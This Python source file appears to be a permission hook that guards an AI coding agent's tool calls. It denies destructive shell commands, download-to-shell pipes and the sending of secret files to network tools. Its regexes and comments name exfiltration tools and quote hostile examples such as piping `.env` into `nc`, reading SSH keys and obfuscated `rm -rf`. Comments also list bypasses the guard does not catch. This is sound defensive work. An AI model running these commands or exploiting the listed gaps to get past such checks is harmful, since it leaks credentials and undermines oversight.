_PRESENCE_CHECK_RE = re.compile(r"^(test\b|\[|ls\b|stat\b)")
_SINK_WORD_RE = re.compile(
    r"(?<![\w.~-])(curl|wget|scp|sftp|rsync|nc|ncat|socat|telnet|ssh|iwr|irm"
    r"|invoke-webrequest|invoke-restmethod)(?:\.exe)?(?![\w.-])"
    r"|/dev/tcp|(?<![\w.-])gh\s+gist(?![\w.-])"
)
# WHY a sink is searched in the WHOLE command (security review of PR #575, HIGH): the earlier check
# judged argv[0] of each pipeline and missed `env curl`, `bash -c "cat .env | nc ..."`,
# `(nc ...) < .env`, a newline separator, `${IFS}` and `|&`.
_SEPARATOR_TOKEN_RE = re.compile(r"^[|&;()]+$")
_SSH_FAMILY = frozenset({"ssh", "scp", "sftp"})


def _normalize_for_transfer(cmd_lower: str) -> str:
    text = re.sub(r"\$\{ifs\}|\$ifs", " ", cmd_lower)
    return text.replace("\r", " ").replace("\n", " ; ")


def _operand_names_secret(token: str) -> bool:
    """A word that names a secret-looking local file, not a URL or a header value.

    WHY: `https://host/?token=1` and `Authorization: Bearer $TOKEN` name no local file, so they
    must not block legitimate API use. A token that is a whole command string is judged word by
    word.
    """
    for word in token.split() or [token]:
        if word.startswith("$") or "://" in word or word.endswith(":"):
            continue
        if _token_names_secret(word):
            return True
    return False


def _token_names_secret(token: str) -> bool:
    text = _strip_neutral_ci_job_names(_dequote(_expand_short_names(token)))
    return any(pattern in text for pattern in SENSITIVE_PATH_PATTERNS)


def _is_transfer_of_secret(cmd_lower: str) -> bool:
    """A secret-looking file is sent to a network program anywhere in the same command.

    WHY (security review of PR #575): a sink word anywhere in the command, plus a
    secret-looking operand anywhere in the command. The `-i` identity operand is skipped only when
    the command segment itself is ssh, scp or sftp.
    """
    text = _normalize_for_transfer(cmd_lower)
    try:
        lex = shlex.shlex(text, posix=True, punctuation_chars=True)
        lex.whitespace_split = True
        tokens = list(lex)
    except ValueError:
        return bool(_SINK_WORD_RE.search(text)) and _mentions_sensitive(text)
    if not _SINK_WORD_RE.search(" ".join(tokens)):
        return False
    segments: list[list[str]] = [[]]
    for token in tokens:
        if _SEPARATOR_TOKEN_RE.match(token):
            segments.append([])
        else:
            segments[-1].append(token)
    for segment in segments:
        head = (
            segment[0].replace("\\", "/").rsplit("/", 1)[-1].removesuffix(".exe") if segment else ""
        )
        skip_next = False
        for token in segment:
            if skip_next:
                skip_next = False
                continue
            if head in _SSH_FAMILY and token == "-i":  # identity file: authenticates, not sent
                skip_next = True
                continue
            if _operand_names_secret(token):
                return True
    return False


# Shell tools besides Bash. Only denies carry over to them: nothing is ever auto-allowed here.
_OTHER_SHELL_TOOLS = ("PowerShell", "Monitor")
# The PowerShell spelling of `rm -rf`: recursive AND forced delete in one statement, including
# the built-in aliases and abbreviated parameters (`rm -r -fo`). `-f` alone is left out: it is
# ambiguous with -Filter and PowerShell rejects it. Not covered: deletes through a pipeline, a
# .NET call or a quoted alias, and -Recurse without -Force.
_PS_RECURSIVE_DELETE_RE = re.compile(
    r"(?:\bremove-item\b|(?:^|[;|&{(\n])\s*(?:rm|ri|del|erase|rd|rmdir)\b)"
    r"(?=[^;|\n]*\s-r(?:e(?:c(?:u(?:r(?:se?)?)?)?)?)?\b)"
    r"(?=[^;|\n]*\s-fo(?:r(?:ce?)?)?\b)",
    re.IGNORECASE,
)
# PowerShell drops a backtick before an ordinary character (f`orce is force), joins lines on a
# trailing one, and takes en/em dashes as parameter prefixes.
_PS_LINE_CONTINUATION_RE = re.compile(r"`\r?\n")
# Which letters are escapes differs between PowerShell 5.1 and 7, so strip them all: this view is
# only checked, never run, and has to err toward deny.
_PS_ESCAPE_RE = re.compile(r"`(?=\S)")
_PS_DASHES = str.maketrans({"\u2013": "-", "\u2014": "-", "\u2015": "-"})
# PowerShell's own readers, rewritten to `cat` so the secret-read rules see them. Only a reader
# that starts the command, the same limit as for Bash (`x && cat .env` is not caught either).
_PS_READER_RE = re.compile(
    r"^\s*(?:get-content|gc|select-string|sls|copy-item|cpi)(?=\s)", re.IGNORECASE
)


def _shell_view(tool_name: str, command: str) -> str:
    """The command as the Bash rules can read it. Only PowerShell needs rewriting."""
    if tool_name != "PowerShell":
        return command
    command = _PS_LINE_CONTINUATION_RE.sub(" ", command)
    command = _PS_ESCAPE_RE.sub("", command).translate(_PS_DASHES)
    return _PS_READER_RE.sub("cat", command)


def decide(tool_name: str, tool_input: dict) -> tuple[str, str]:
    """Return (behavior, message) tuple."""
    # WHY this check runs BEFORE the ALWAYS_SAFE_TOOLS early-return, the only
    # place in this file that does (Credential Non-Possession P1.1, found
    # live 2026-09-12 -- see _targets_sensitive_config_read()'s own WHY
    # comment above for the incident): "read-only tools never modify state"
    # is true but incomplete -- a read-only tool can still DISCLOSE state it
    # should not, and Read/Grep/Glob on a sensitive-path-shaped target
    # (Claude Code's own MCP config files among them) disclose plaintext
    # secrets in one call. This is a hard deny, not routed through the
    # "ask" tier at all, because there is no legitimate reason for Claude to
    # read these files directly.
    if _targets_sensitive_config_read(tool_name, tool_input):
        if tool_name == "Glob":
            return ("allow", "")  # names only: a presence check
        if tool_name in ("Read", "Grep"):
            return ("ask", SENSITIVE_READ_ASK_MSG)  # direct content read
        return (
            "deny",
            "Blocked: this path matches a sensitive-path pattern (see "
            "hooks/permission_policy.py's SENSITIVE_PATH_PATTERNS) -- "
            "commonly because it is (or is named like) an MCP server config "
            "storing credentials in plaintext under mcpServers.*.env. Note: "
            "a project-committed .mcp.json manifest using ${VAR} "
            "substitution rather than literal secrets is also denied here "
            "-- this gate cannot distinguish the two at decision time and "
            "errs toward blocking.",
        )

    # WHY: read-only tools never modify state — safe to auto-approve
    if tool_name in ALWAYS_SAFE_TOOLS:
        return ("allow", "")

    if tool_name in _OTHER_SHELL_TOOLS:
        command = _shell_view(tool_name, str(tool_input.get("command", "")))
        behavior, message = decide("Bash", {"command": command})
        if behavior == "deny":
            return (behavior, message)
        if _PS_RECURSIVE_DELETE_RE.search(command):
            return ("deny", "Blocked dangerous command: Remove-Item -Recurse -Force")
        return ("ask", "")

    if tool_name == "Bash":
        command = tool_input.get("command", "")
        cmd_lower = command.lower().strip()
        cmd_scan = _dequote(cmd_lower)

        # WHY: check dangerous first — deny takes priority over allow
        # WHY cmd_scan (dequoted), not cmd_lower: `rm -r'f' /` degrades this
        # deny to a bare "ask" under a raw substring scan -- independently
        # reproduced before this fix. See _dequote's docstring.
        # WHY (2026-11-01, same class as the force-push fix): a substring hit on
        # a command that only prints or moves text (`grep "rm -rf" notes`,
        # `echo "DROP TABLE"`, `git commit -m "... sudo ..."`) executes nothing.
        # Only a command that is not provably inert text is judged by the list.
        inert_text = is_inert_text_command(command)
        for pattern in DANGEROUS_PATTERNS:
            # WHY redirections are never exempt (Codex review of #523): `cat disk.img > /dev/sdb`
            # is a destructive write even though `cat` only copies text.
            if pattern.lower() in cmd_scan and (not inert_text or pattern.startswith(">")):
                return ("deny", f"Blocked dangerous command: {pattern}")
        # WHY: the list above has "curl | bash" with a literal pipe, which misses
        # the usual `curl <url> | bash` shape. Same for wget.
        if not inert_text and _PIPE_TO_SHELL_RE.search(command):
            return ("deny", "Blocked dangerous command: download piped to a shell")

        force_reason = _force_push_denial(command, cmd_scan)
        if force_reason:
            return ("deny", f"Blocked dangerous command: git push --force ({force_reason})")

        if _EVAL_COMMAND_RE.search(command):
            return ("deny", "Blocked dangerous command: eval")

        if _GH_AUTH_TOKEN_RE.search(command):
            return ("deny", "Blocked dangerous command: gh auth token")

        # Candidate: a secret-looking file sent to a network sink is a transfer to a third party.
        if _is_transfer_of_secret(cmd_lower):
            return ("deny", "Blocked: a secret-looking file is sent to a network sink.")
        # WHY: any command with chaining operators is not safe to auto-approve,
        # even if it starts with a safe prefix like "git status && rm -rf /"
        for op in CHAIN_OPERATORS:
            if op in command:
                return ("ask", "")

        # Candidate: presence check (does the file exist, what is its size or type) is allowed.
        if _PRESENCE_CHECK_RE.match(cmd_lower) and _mentions_sensitive(cmd_lower):
            return ("allow", "")
        # WHY checked before the safe-prefix loop below: cat/head/tail are
        # "safe" prefixes for ordinary files, but reading a secret is not
        # made safe just because the read itself has no side effects.
        if _reads_sensitive_path(cmd_lower):
            # The prompt message is set only for a command that NAMES a secret-looking file;
            # bare 'git show <ref>' keeps the silent ask it has always had.
            return ("ask", SENSITIVE_READ_ASK_MSG if _names_a_sensitive_path(cmd_lower) else "")

        # WHY: safe bash prefixes are read-only or standard dev tools
        # Only checked AFTER chain operators are excluded
        for prefix in SAFE_BASH_PREFIXES:
            if _matches_safe_prefix(cmd_lower, prefix.lower()):
                return ("allow", "")

    # WHY: default to asking — explicit user consent for unknown operations
    return ("ask", "")


# WHY exempt exactly one shape: a canonical UUID is what Claude Code emits as a
# session id. The card and phone patterns in redact_secrets alter about 0.5% of
# random UUIDs, which would sever the link from a telemetry row to its session.
# Only this exact shape is exempt. A token that uses the same charset is still
# redacted, because it does not match this pattern.
_SESSION_UUID_RE = re.compile(
    r"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}"
)


def _safe_session_id(raw: object) -> str:
    """Return the session id as it may be written to telemetry.

    Bound the input first: redact_secrets is not linear on long input. Then
    redact everything that is not a canonical UUID, and only then cap the
    length, so a cut cannot leave part of a token behind.
    """
    text = str(raw or "")[:512]
    if _SESSION_UUID_RE.fullmatch(text):
        return text
    return redact_secrets(text)[:128]


def _log_deny(trigger_type: str, message: str, session_id: object) -> None:
    """Record one deny in hooks/lib telemetry, for a measurable false-positive rate.

    WHY: the solo-autonomy profile emits only "deny", and until now the log
    held no deny rows at all for this hook (2026-10-14 audit: 207 old "ask"
    rows from May, zero deny). Without a denominator the false-positive rate
    of a deny cannot be measured. Only the rule category and the constant
    deny message are logged, never the command: a command can carry a
    token, and the telemetry file is not a secret store.

    Called only AFTER the decision was printed (see main()). The flush below
    makes sure the decision is out even if the log write then stalls.

    NOT every deny is recorded, and the count is therefore a lower bound:
    - runs with CLAUDE_INVOKED_BY set (nested claude, subagents) are skipped
      by log_hook_trigger itself;
    - a fail-closed deny that hook_main emits after a crash or timeout never
      reaches main()'s logging line.
    """
    try:
        sys.stdout.flush()
        log_hook_trigger(
            hook_name="permission_policy",
            trigger_type=trigger_type,
            action="block",
            sample=message[:200],
            session_id=_safe_session_id(session_id),
        )
    except Exception:
        # WHY: a logging failure must never change the verdict this hook emits.
        pass


def main() -> None:
    data = parse_stdin()
    if not data:
        return

    tool_name = data.get("tool_name", data.get("tool", ""))
    tool_input = get_tool_input(data)

    behavior, message = decide(tool_name, tool_input)

    # WHY emit ONLY on "deny" and stay silent on "ask"/"allow" (owner decision,
    # 2026-09-02): this hook sat on the dead PermissionRequest event for six
    # weeks; the day it was re-wired to PreToolUse/Bash, every routine command
    # with `&&`/`;`/`|` -- i.e. most real commands -- started raising a
    # confirmation dialog in every open session, because decide() returns
    # "ask" for any chain operator and for anything outside SAFE_BASH_PREFIXES.
    # The owner works solo on his own machine and runs tasks unattended
    # overnight; a per-tool-call prompt is a blocker, not a safeguard, for that
    # threat model (see the project's solo-autonomy feedback memory). Emitting
    # nothing lets the static `Bash(*)` allow rule apply, so the only thing
    # this hook does on his machine is what he actually wants from it: hard
    # DENY on DANGEROUS_PATTERNS. decide() itself is unchanged -- its
    # three-way verdict is still tested and still available to any consumer
    # that wants the "ask" tier (a team install, a stricter profile).
    #
    # WHY emit_permission_decision, not a hand-built PermissionRequest JSON:
    # this is a PreToolUse hook, whose SDK-documented output field is
    # hookSpecificOutput.permissionDecision (see lib/runtime.py's
    # emit_permission_decision docstring), not PermissionRequest's
    # decision.behavior shape.
    #
    # WHY escalate ONE specific "ask" case to "deny" here in main(), rather
    # than changing decide()'s own return value (Credential Non-Possession
    # Phase 1 kill analysis, 2026-09-12, see
    # docs/credential-broker-pilot-threat-model.md): decide()'s three-way
    # verdict for a sensitive-path read (`cat .env`, `cat ~/.ssh/id_rsa`, ...)
    # is "ask" -- correct and still tested as "ask" for a profile where "ask"
    # actually prompts the user (a team install, a stricter profile). On
    # THIS solo-autonomy machine specifically, "ask" is silently dropped by
    # the paragraph above, which makes a sensitive-path read behave exactly
    # like "allow" -- verified live: `hooks/settings.json` has zero deny
    # rules for `.env`/`.ssh`/credential-file reads, and a proposed
    # credential-broker pilot was rejected specifically because of this gap.
    # A sensitive-path read is not the same class of interruption as the
    # routine chain-operator "ask" the 2026-09-02 fix was built to silence --
    # blocking `cat .env` outright does not stop ordinary unattended work the
    # way per-command confirmation dialogs did. So: on THIS profile only,
    # re-derive whether this specific "ask" NAMES a sensitive path and
    # escalate just that narrower case to a hard, always-emitted "deny" --
    # decide()'s own contract, and its 13 existing "ask" tests, are
    # untouched.
    #
    # WHY `_names_a_sensitive_path()`, NOT `_reads_sensitive_path()` (skeptic-
    # found, 2026-09-12, confirmed by direct trace before fixing): the first
    # cut called `_reads_sensitive_path()` directly, which ALSO returns True
    # for bare `git show <ref>` / `git log -p` / bare `git diff <refs>` --
    # commands whose blast radius can't be verified from the text at all, a
    # different risk reason than "this names something secret-looking".
    # Escalating THOSE to hard-deny would have silently turned ordinary,
    # extremely common commands like `git show HEAD` into a hard block with
    # zero relation to credentials. `_names_a_sensitive_path()` only fires
    # for the actual SENSITIVE_PATH_PATTERNS substring match branches.
    #
    # KNOWN, ACCEPTED LIMITS of this narrow fix (skeptic-found, not closed
    # here -- see docs/credential-broker-pilot-threat-model.md for the full
    # kill-analysis discipline this follows): (1) an alternate reader not in
    # `_PATH_SENSITIVE_READ_PREFIXES` (`less .env`, `bash -c "cat .env"`,
    # `sed '' .env`) or a sensitive read placed AFTER a chain operator
    # (`echo x && cat .env`) is not caught -- these were ALREADY effectively
    # allowed before this fix (silently-dropped "ask"), so this is not a
    # regression, only an incomplete improvement; (2) SENSITIVE_PATH_PATTERNS
    # is a substring scan and can false-positive on legitimate names
    # (`.env.example`, `secretsanta.txt`) -- previously harmless at the
    # silently-dropped "ask" tier, now a real (safe-direction) block with no
    # in-session recourse. Both are real, named limits, not silently ignored
    # -- revisit only if actually observed to cause real friction, per this
    # session's own established "wait for real signal, don't polish
    # speculatively" discipline (see the routing-floor freeze-gate decision
    # the same night).
    # WHY raw here: every operation on session_id (str, redaction, cap) happens
    # inside _log_deny's try block, so a failure there can never reach the verdict.
    session_id = data.get("session_id")
    if behavior == "deny":
        trigger = (
            "dangerous_command"
            if message.startswith("Blocked dangerous command")
            else "sensitive_config_read"
        )
        # WHY the decision goes out BEFORE the log line: the harness times this
        # hook out at 5 s (settings.json), while hook_main waits 30 s. A slow
        # log write placed first could let the 5 s timeout land before any
        # decision is printed.
        emit_permission_decision(decision=behavior, reason=message)
        _log_deny(trigger, message, session_id)
    elif behavior == "ask" and (
        (tool_name in ("Read", "Grep") and message == SENSITIVE_READ_ASK_MSG)
        or (
            tool_name in ("Bash", *_OTHER_SHELL_TOOLS)
            and _names_a_sensitive_path(
                _shell_view(tool_name, str(tool_input.get("command", ""))).lower().strip()
            )
        )
    ):
        # Candidate (owner decision 2026-11-26): a direct content read asks, not silently dropped.
        emit_permission_decision(decision="ask", reason=SENSITIVE_READ_ASK_MSG)


if __name__ == "__main__":
    # WHY fail_closed=True: this hook's job is to deny dangerous Bash
    # commands (rm -rf, curl|bash, DROP TABLE, ...) -- same category as
    # input_guard.py/mcp_response_guard.py/pre_commit_guard.py, which all
    # fail closed on crash/timeout per utils.hook_main's own rationale.
    # Failing open here would silently let exactly the commands this hook
    # exists to block through if the hook itself crashed or hung.
    hook_main(main, fail_closed=True)
